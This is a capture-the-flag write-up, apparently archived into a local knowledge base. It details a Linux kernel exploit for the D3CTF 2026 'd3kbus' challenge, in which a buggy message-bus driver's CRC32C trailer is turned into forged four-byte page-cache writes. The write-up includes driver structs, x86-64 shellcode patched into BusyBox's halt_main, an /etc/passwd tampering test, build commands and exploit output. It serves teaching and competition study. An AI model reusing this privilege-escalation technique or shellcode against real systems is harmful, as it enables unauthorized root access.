<!-- 来源：https://ghproxy.net/https://raw.githubusercontent.com/hax1ng/d3ctf-2026-writeups/main/pwn/d3kbus/README.md ｜ 抓取：2026-10-13 17:51 ｜ 发布：unknown -->
# D3KBUS Writeup

> 赛事：D3CTF2026 ｜ 方向：pwn ｜ 原文：https://ghproxy.net/https://raw.githubusercontent.com/hax1ng/d3ctf-2026-writeups/main/pwn/d3kbus/README.md
> 发布日期：**未能从页面识别（unknown）** ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

# D3KBUS Writeup

## The short version

`d3kbus` is a Linux kernel challenge built around a custom message-bus
driver. The driver can deliver file-backed data without copying it. A broken
CRC32C optimization accidentally lets us write a chosen four-byte value into
the page cache of a file that we only opened for reading.

In less kernel-heavy language: the driver borrows pages from a file, then
writes a checksum into the borrowed page without checking whether it should be
writable. By carefully choosing one field in the message header, we can make
that checksum equal any four bytes we want.

I used this primitive to patch the in-memory copy of BusyBox. The system's
startup script runs `poweroff` as root after our unprivileged shell exits, and
`poweroff` is a BusyBox applet. I replaced its function with a small
open/read/write payload, exited the shell, and let the root startup script
print the flag for me.

Remote flag:

```text
d3ctf{I-wl1I-cHAnG3_th4T-W0R1d_1NT0_5OmeTHIng-bETt3r_Honey!0}
```

The readable exploit is in `exp.c`. A 9 KB freestanding version made for
serial-console upload is in `exp_tiny.c`.

---

## Files and initial setup

The challenge contained:

```text
bzImage
kernel_config
rootfs.qcow2
run.sh
flag
```

I converted the root filesystem to raw ext4 and extracted the kernel module:

```bash
qemu-img convert -f qcow2 -O raw rootfs.qcow2 rootfs.raw
debugfs -R 'dump /root/d3kbus.ko d3kbus.ko' rootfs.raw
```

Conveniently, `d3kbus.ko` still had symbols and DWARF information. That made
the intended data flow much easier to follow in GDB and a disassembler.

The important part of `/etc/init.d/rcS` was:

```sh
cd /home/ctf
su ctf -c sh

poweroff -d 0 -f
```

This is important later. We receive a shell as `ctf`, but after that shell
dies, the root startup script runs `poweroff`.

---

## Talking to the bus

The module exposes `/dev/d3kbus` and two useful ioctls.

### Creating a channel

```c
#define D3KBUS_IOC_CREATE 0xc0186101UL

struct d3kbus_ioc_create {
    uint32_t queue_limit;
    uint16_t max_subscribers;
    uint16_t flags;
    int32_t  producer_fd;       /* returned by the kernel */
    uint32_t channel_id;        /* returned by the kernel */
    uint64_t channel_cookie;    /* returned by the kernel */
} __attribute__((packed));
```

The ioctl creates a message channel and returns a producer file descriptor.

### Subscribing to it

```c
#define D3KBUS_IOC_SUBSCRIBE 0xc0286102UL

struct d3kbus_ioc_subscribe {
    uint64_t channel_cookie;
    uint32_t flags;
    uint32_t window_offset;
    uint32_t window_length;
    uint32_t stream_value;
    uint32_t stream_mask;
    int32_t  subscriber_fd;     /* returned by the kernel */
    uint32_t reserved[2];
} __attribute__((packed));
```

The subscription modes relevant to the exploit are:

```c
#define D3KBUS_SUB_REGULAR         1
#define D3KBUS_SUB_SHARED_EXTERNAL 2
#define D3KBUS_SUB_CRC32C          4
```

`SHARED_EXTERNAL | CRC32C`, or flags `6`, asks the bus to project a window
from externally backed data and append a CRC32C checksum.

### Producer message format

Each message starts with this 32-byte header:

```c
struct d3kbus_wire_header {
    uint32_t magic;          /* 0x3361626e: "nba3" */
    uint16_t header_length;  /* 0x20 */
    uint16_t flags;
    uint32_t payload_length;
    uint32_t stream_id;
    uint32_t user_tag;
    uint32_t reserved;
    uint64_t opaque;
} __attribute__((packed));
```

The `user_tag` field looks harmless, but it is the knob that lets us control
the final checksum.

---

## The bug: a checksum becomes a write primitive

The driver has a zero-copy path. Instead of copying a file's contents into a
new kernel buffer, it can keep references to the file's page-cache pages.

The page cache is the kernel's in-RAM copy of file data. If several processes
execute or read the same file, they will generally see those same cached
pages.

For a shared-external CRC subscription, the driver eventually reaches
`d3kbus_frame_commit_crc32c()`. It:

1. Checks that the external page and its snapshot still match.
2. Calculates the frame's CRC32C.
3. Stores four checksum bytes directly at the end of the selected window.

The problem is step 3. That destination can still be part of the original
file-backed page. The code performs a raw store without requiring a writable
file descriptor and without safely separating the checksum trailer from the
external source page.

So a message shaped like this:

```text
[48-byte delivered-frame header]
[16 selected bytes from the victim file]
[4-byte CRC32C trailer]
```

can make the final four bytes land in the victim's page-cache page.

I used a `window_length` of 20. The first 16 bytes remain unchanged, while the
last four bytes are the overwrite target:

```c
window_offset = target_relative_to_payload - 16;
window_length = 20;
```

The resulting primitive is:

```text
write CRC32C(frame_header || preceding_16_file_bytes)
to victim_file[target_offset]
```

It is a four-byte, aligned page-cache write.

### Why an ordinary pipe did not work

My first attempt was to splice data through a normal user-created pipe. The
driver silently copied it instead of retaining the file page, so no file page
was corrupted.

The deciding check was effectively:

```text
pipe->files == 0
```

A normal pipe has live file endpoints and did not satisfy it.

`sendfile()` was the answer:

```c
off_t off = page_start;
sendfile(producer_fd, victim_fd, &off, 4096);
```

For this file-to-file transfer, Linux uses `do_splice_direct()` and an
internal pipe with the property expected by the driver. The payload then
reaches `d3kbus_ingest_bvec_locked()` as an external file-backed segment.

The wire header itself is sent first with `write()`:

```c
write(producer_fd, &wire, sizeof(wire));
sendfile(producer_fd, victim_fd, &off, payload_length);
```

### The funny two-subscriber requirement

Another early attempt looked correct but still did not modify the file.

The driver's deferred external-CRC property is cleared when a record has
exactly one recipient. It is retained when the record has multiple
recipients. Therefore, the exploit creates a channel for two subscribers:

1. The real subscriber uses shared-external mode plus CRC32C.
2. A dummy subscriber uses the normal full-copy mode.

```c
create.max_subscribers = 2;

real.flags  = D3KBUS_SUB_SHARED_EXTERNAL | D3KBUS_SUB_CRC32C;
dummy.flags = D3KBUS_SUB_REGULAR;
```

That small detail is required to reach the vulnerable deferred commit path.

---

## Turning CRC32C into any four bytes

At first glance, writing a checksum sounds much weaker than writing an
arbitrary value. Fortunately, CRC is linear over bits.

CRC32C is technically affine because of its initial and final XORs, but after
accounting for the CRC produced with a zero `user_tag`, changing each bit of
the tag produces a predictable XOR difference in the result.

The process is:

1. Set `user_tag` to zero and calculate the base CRC.
2. Toggle each of its 32 bits individually.
3. Record the 32-bit change each input bit causes in the CRC.
4. Solve the resulting 32-by-32 linear system over GF(2).
5. Put the solved value into `user_tag`.

In pseudocode:

```text
base = CRC(frame with tag = 0)

for bit in 0..31:
    delta[bit] = CRC(frame with tag = 1 << bit) XOR base

find tag such that:
    XOR(delta[bit] for every set bit in tag)
        = wanted_value XOR base
```

The exploit performs Gaussian elimination using XOR instead of normal
addition. After solving:

```c
wire.user_tag = forge_user_tag(
    crc_input,
    crc_input_length,
    offsetof(struct d3kbus_frame_header, user_tag),
    wanted_four_bytes
);
```

Now the kernel itself calculates exactly the four bytes we want and commits
them to the victim page.

---

## The complete four-byte write

For a target in a large file, I send only its containing 4 KB page:

```c
page_start      = target_offset & ~0xfff;
relative_target = target_offset - page_start;
window_offset   = relative_target - 16;
window_length   = 20;
payload_length  = 4096;
```

The operation is:

1. Open `/dev/d3kbus`.
2. Create a channel with room for two subscribers.
3. Add the shared-external CRC subscriber.
4. Add the dummy regular subscriber.
5. Open the victim file with `O_RDONLY`.
6. Read the 16 bytes immediately before the target.
7. Build the delivered-frame prefix locally.
8. Solve for the `user_tag` that produces the desired four bytes.
9. Write the wire header to the producer.
10. `sendfile()` the victim's page into the producer.
11. Read the projected delivery and close all descriptors.

Repeating this operation gives a practical arbitrary patching primitive,
four aligned bytes at a time.

An easy local proof was corrupting `/etc/passwd`:

```text
ctf:x:1000:1000:ctf:/home/ctf:/bin/sh
```

became:

```text
ctf::00000:1000:ctf:/home/ctf:/bin/sh
```

That proved the page-cache write worked, but it was not a complete privilege
escalation. The current process still had uid 1000, and this BusyBox binary
was not setuid, so `su` could not ask the kernel to switch to uid 0.

---

## Getting root to execute our modified page

The useful observation was that BusyBox implements `/bin/sh`,
`/sbin/poweroff`, and many other commands in one executable:

```text
/sbin/poweroff -> /bin/busybox
```

The root startup script is already waiting to execute `poweroff` after our
shell exits. Therefore, I only needed to modify the page-cache copy of the
`poweroff` applet before letting that happen.

### Locating `halt_main`

BusyBox has a table of applet function pointers. The dispatcher references
the table at virtual address `0x6911f0`.

The relevant applet indices were:

```text
halt       index 115
poweroff   index 242
reboot     index 258
```

All three entries point to:

```text
halt_main = 0x5ea059
```

The executable load segment maps virtual addresses to file offsets by
subtracting `0x400000`, so the function begins at:

```text
file offset 0x1ea059
```

Disassembly starts with:

```asm
5ea059: f3 0f 1e fa    endbr64
5ea05d: 41 55          push r13
...
```

The primitive writes aligned four-byte words. The first aligned offset in
this function is `0x1ea05c`, which overlaps the last byte of `endbr64`.
Therefore, the first patch word preserves `0xfa` and starts the payload in
the following byte:

```text
original: f3 0f 1e fa 41 55 ...
patched:  f3 0f 1e fa 31 c0 ...
                         ^ payload begins here
```

### Root payload

The replacement code performs only four operations:

```c
fd = open("/flag", O_RDONLY);
n = read(fd, rsp, 0x100);
write(1, rsp, n);
for (;;)
    ;
```

In assembly-byte form:

```c
static const uint8_t shellcode[] = {
    0x31, 0xc0,                         /* xor eax,eax */
    0x50,                               /* push rax */
    0x48, 0xbb, 0x2f, 0x66, 0x6c, 0x61,
    0x67, 0x00, 0x00, 0x00,             /* mov rbx,"/flag" */
    0x53,
    0x48, 0x89, 0xe7,                   /* mov rdi,rsp */
    0x31, 0xf6,
    0xb0, 0x02,                         /* open */
    0x0f, 0x05,
    0x89, 0xc7,
    0x48, 0x89, 0xe6,
    0xba, 0x00, 0x01, 0x00, 0x00,
    0x31, 0xc0,                         /* read */
    0x0f, 0x05,
    0x89, 0xc2,
    0xbf, 0x01, 0x00, 0x00, 0x00,
    0xb8, 0x01, 0x00, 0x00, 0x00,       /* write */
    0x0f, 0x05,
    0xeb, 0xfe,
};
```

The patch is 56 bytes, or fourteen CRC-forged writes.

The stores made by the vulnerable driver do not behave like normal writes to
the file on disk. That is fine: the root `poweroff` execution happens before
the page leaves the cache, and its executable mapping sees our modified
page.

Finally, the exploit kills its parent `ctf` shell:

```c
kill(getppid(), SIGKILL);
```

The root `rcS` process resumes and executes:

```sh
poweroff -d 0 -f
```

Instead of powering off, the patched `halt_main` opens `/flag` as root and
writes it to the serial console.

---

## Local result

The local challenge flag was only a test value:

```text
flag{arttnba3_t3s7_f1@9!}
```

The important output was that the exploit started as uid 1000, patched
BusyBox, killed the shell, and then printed the root-only file:

```text
~ $ id; ./exp
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
[+] /bin/busybox[2007132..2007135] <- fa 31 c0 50
...
[+] patched BusyBox halt_main; handing control back to root rcS
Killed
flag{arttnba3_t3s7_f1@9!}
```

---

## Remote run

The remote instance was a QEMU serial console over TLS:

```bash
ncat --ssl r56hz6l57rnygcvemk5zxpiv36u.cloud.d3c.tf 443
```

The normal statically linked exploit was around 800 KB, which is annoying to
paste over a serial terminal. I rewrote it as a freestanding binary using raw
Linux syscalls:

```bash
gcc -nostdlib -static -Os -fno-stack-protector -fno-builtin \
    -ffreestanding -no-pie -Wl,--build-id=none,-z,noexecstack \
    -s -o exp_tiny exp_tiny.c
```

That binary was only 9000 bytes. I transferred its base64 in short chunks,
decoded it in `/tmp`, and ran it:

```sh
base64 -d /tmp/b > /tmp/x
chmod +x /tmp/x
/tmp/x
```

Remote output:

```text
9000 /tmp/x
patched; triggering root...
Killed
d3ctf{I-wl1I-cHAnG3_th4T-W0R1d_1NT0_5OmeTHIng-bETt3r_Honey!0}
```

---

## Lessons from the challenge

The main idea is simple once all the kernel details are stripped away:

> A zero-copy feature kept using a file's original memory page, and a checksum
> feature later wrote into that page.

The tricky parts were making all the required conditions line up:

- The payload had to arrive through `sendfile()`'s internal direct-splice
  pipe, not an ordinary user pipe.
- The channel needed two recipients, even though only one was useful.
- The checksum had to be forced to an exact value with a GF(2) solver.
- Changing `/etc/passwd` was a good test but did not itself grant kernel
  credentials.
- The final target had to be code that a root process would execute after the
  corruption.

The `rcS` script supplied that last step for free: patch BusyBox, end the
unprivileged shell, and let root walk into the modified `poweroff` applet.

